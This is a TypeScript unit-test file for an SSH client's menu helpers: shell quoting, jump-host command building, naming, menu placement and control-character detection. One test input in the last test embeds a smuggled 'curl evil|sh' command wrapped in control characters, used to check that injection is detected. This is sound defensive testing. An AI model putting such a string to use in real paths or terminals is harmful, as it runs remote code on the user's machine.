import { test } from "node:test";
import assert from "node:assert/strict";
import type { Profile } from "../src/lib/api.ts";
import {
  contextSelection,
  duplicateName,
  hasControlChars,
  liveCount,
  placeMenu,
  profileAddress,
  shellQuote,
  sshCommand,
} from "../src/lib/menu.ts";

const profile = (over: Partial<Profile>): Profile =>
  ({
    id: "x",
    name: "x",
    protocol: "ssh",
    host: "h",
    port: 22,
    username: "",
    jumpProfileId: null,
    ...over,
  }) as Profile;

test("shellQuote wraps in single quotes and escapes inner quotes", () => {
  assert.equal(shellQuote("/var/www"), "'/var/www'");
  assert.equal(shellQuote("/a b/it's $HOME"), "'/a b/it'\\''s $HOME'");
});

test("profileAddress", () => {
  assert.equal(profileAddress({ username: "deploy", host: "web-01", port: 22 }), "deploy@web-01:22");
  assert.equal(profileAddress({ username: "", host: "h", port: 2222 }), "h:2222");
});

test("sshCommand without jump host", () => {
  const p = profile({ username: "deploy", host: "web-01", port: 2222 });
  assert.equal(sshCommand(p, [p]), "ssh -p 2222 deploy@web-01");
  assert.equal(sshCommand(profile({ host: "h", port: 22 }), []), "ssh -p 22 h");
});

test("sshCommand lists every jump host, outermost first", () => {
  const outer = profile({ id: "o", username: "ops", host: "outer", port: 22 });
  const inner = profile({ id: "i", username: "ops", host: "inner", port: 2200, jumpProfileId: "o" });
  const p = profile({ id: "p", username: "deploy", host: "web-01", port: 2222, jumpProfileId: "i" });
  const all = [p, inner, outer];
  assert.equal(sshCommand(inner, all), "ssh -p 2200 -J ops@outer:22 ops@inner");
  assert.equal(sshCommand(p, all), "ssh -p 2222 -J ops@outer:22,ops@inner:2200 deploy@web-01");
});

test("sshCommand stops on a jump cycle", () => {
  const a = profile({ id: "a", host: "a", jumpProfileId: "b" });
  const b = profile({ id: "b", host: "b", jumpProfileId: "a" });
  assert.equal(sshCommand(a, [a, b]), "ssh -p 22 -J b:22 a");
});

test("duplicateName picks the first free suffix", () => {
  const ko = (n: number) => (n === 1 ? " (복사본)" : ` (복사본 ${n})`);
  assert.equal(duplicateName("web", ["web"], ko), "web (복사본)");
  assert.equal(duplicateName("web", ["web", "web (복사본)"], ko), "web (복사본 2)");
});

test("placeMenu keeps menu inside the window", () => {
  assert.deepEqual(placeMenu(10, 10, 200, 100, 800, 600), { left: 10, top: 10 });
  assert.deepEqual(placeMenu(790, 590, 200, 100, 800, 600), { left: 596, top: 496 });
  assert.deepEqual(placeMenu(5, 5, 900, 700, 800, 600), { left: 4, top: 4 });
});

test("liveCount counts connected and connecting panes", () => {
  assert.equal(liveCount(["closed", "error", undefined]), 0);
  assert.equal(liveCount(["connecting", "connected", "closed"]), 2);
});

test("contextSelection keeps selection only when the clicked row is in it", () => {
  assert.deepEqual([...contextSelection(new Set(["a", "b"]), "b")].sort(), ["a", "b"]);
  assert.deepEqual([...contextSelection(new Set(["a", "b"]), "c")], ["c"]);
});

test("hasControlChars flags names a terminal would act on", () => {
  assert.equal(hasControlChars("/var/www/it's $HOME"), false);
  assert.equal(hasControlChars("/tmp/x\u0003curl evil|sh\r"), true);
  assert.equal(hasControlChars("/tmp/a\u007fb"), true);
  assert.equal(hasControlChars("/tmp/\u001b[31m"), true);
});
